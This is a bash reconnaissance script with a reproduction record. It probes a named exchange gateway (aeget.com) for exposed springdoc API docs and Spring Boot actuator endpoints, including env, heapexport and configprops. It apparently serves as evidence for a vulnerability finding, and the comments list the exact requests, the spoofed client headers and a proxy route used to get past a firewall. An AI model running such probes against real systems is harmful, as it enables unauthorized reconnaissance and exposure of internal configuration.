#!/usr/bin/env bash
# AEGET 合约行情网关 springdoc + actuator 非预期探测
# 用法: bash aeget_springdoc_actuator_probe.sh https://TARGET /futures/fapi/market
# 实测目标: https://aeget.com  /futures/fapi/market
set -u
BASE="${1:-https://aeget.com}"
PFX="${2:-/futures/fapi/market}"
UUID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || python3 -c 'import uuid;print(uuid.uuid4())')

HDR=(-H "platform: web" -H "version: 1.0.0" -H "lang: en" -H "tenantId: 4" -H "asi-uuid: ${UUID}")

echo "== [1] 探测 api-docs / swagger-ui / actuator 候选路径 =="
for p in /v3/api-docs /v3/api-docs/swagger-config /swagger-ui/index.html /swagger-ui.html /actuator /actuator/health; do
  curl -sk -o /dev/null -w "%{http_code} %{size_download}B ${p}\n" "${HDR[@]}" "${BASE}${PFX}${p}"
done

echo "== [2] 拉取 api-docs 全文 =="
curl -sk "${HDR[@]}" "${BASE}${PFX}/v3/api-docs" -o api-docs.json
python3 - <<'PY'
import json, os
if not os.path.exists('api-docs.json') or os.path.getsize('api-docs.json') == 0:
    raise SystemExit('api-docs.json 为空')
try:
    d = json.load(open('api-docs.json'))
except Exception as e:
    raise SystemExit(f'不是 JSON（可能被 SPA 兜底或网关拦截）: {e}')
print('info   :', d.get('info'))
print('servers:', d.get('servers'))
paths = d.get('paths', {})
print('paths  :', len(paths))
for p, v in paths.items():
    for m in v:
        if m.startswith('x-') or m == 'parameters':
            continue
        print(f'  {m.upper():6s} {p}')
PY

echo "== [3] actuator/health 判据 =="
curl -sk "${HDR[@]}" "${BASE}${PFX}/actuator/health"; echo

echo "== [4] 其余 actuator 端点（预期 400/401，若 200 则进一步泄露） =="
for e in env beans heapexport mappings configprops threadexport loggers metrics; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "${BASE}${PFX}/actuator/${e}")
  echo "actuator/${e} -> ${code}"
done

echo "== [5] 从 paths 中筛高风险命名空间做零凭据探测（只读，别打写接口）=="
python3 - <<'PY'
import json, re, subprocess, os, uuid
KEY = re.compile(r'(public|user/|admin/|config|detail|list|export|settings)', re.I)
d = json.load(open('api-docs.json'))
paths = list(d.get('paths', {}).keys())
hot = [p for p in paths if KEY.search(p)]
print('\n'.join(hot) if hot else '(无匹配，人工看 paths 全量)')
PY

# ============================================================
# 实测复现记录（task#37 / finding 835，2026-11-14）
# ============================================================
# 前置：能出站到目标（直连源站被防火墙丢包，实测经平台记录代理出站成功）
# 无需 cookie / token / 账号。以下三条即为最小可用证据集：
#
# 1) v3 文档
#    GET /futures/fapi/market/v3/api-docs HTTP/2
#    Host: aeget.com
#    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
#    Accept: */*
#    => 200 application/json 66360B
#       {"openapi":"3.0.3","info":{"title":"Api Documentation",...},
#        "servers":[{"url":"https://aeget.com:443"}],"paths":{ ...48... }}
#
# 2) v2 文档（同时过边缘可用 App 通道头，本次实测带上即稳定 200）
#    GET /futures/fapi/market/v2/api-docs HTTP/2
#    Host: aeget.com
#    User-Agent: <同上>
#    Productname: hhex
#    Version: 1.6.8
#    tenantId: 3
#    => 200 65096B application/json
#       {"swagger":"2.0","host":"aeget.com","basePath":"/futures/fapi/market","paths":{ ...48... }}
#    判据：v2 与 v3 的 paths 集合完全相同 => 同一服务两套文档出口，合并为一条漏洞
#
# 3) actuator
#    GET /futures/fapi/market/actuator/health
#    => 200 application/vnd.spring-boot.actuator.v3+json
#       {"status":"UP","groups":["liveness","readiness"]}
#
# 交叉证据：历史流量快照 1794445684-2327（2026-11-12 01:08）同端点 200/66360B，
# 请求仅含 Host / UA / Accept，无任何鉴权头。
#
# 判据总结：
#   - 200 + application/json + body 能 json.loads 且 paths 非空  => 真实泄露
#   - 200 但 body 是 HTML/SPA 外壳（含 <div id="app"> 等）        => 网关兜底，假阳性
#   - 404/403                                                    => 未开或已加固
#   - actuator 其余端点 400/401 属正常，health 单独放行同样算有效证据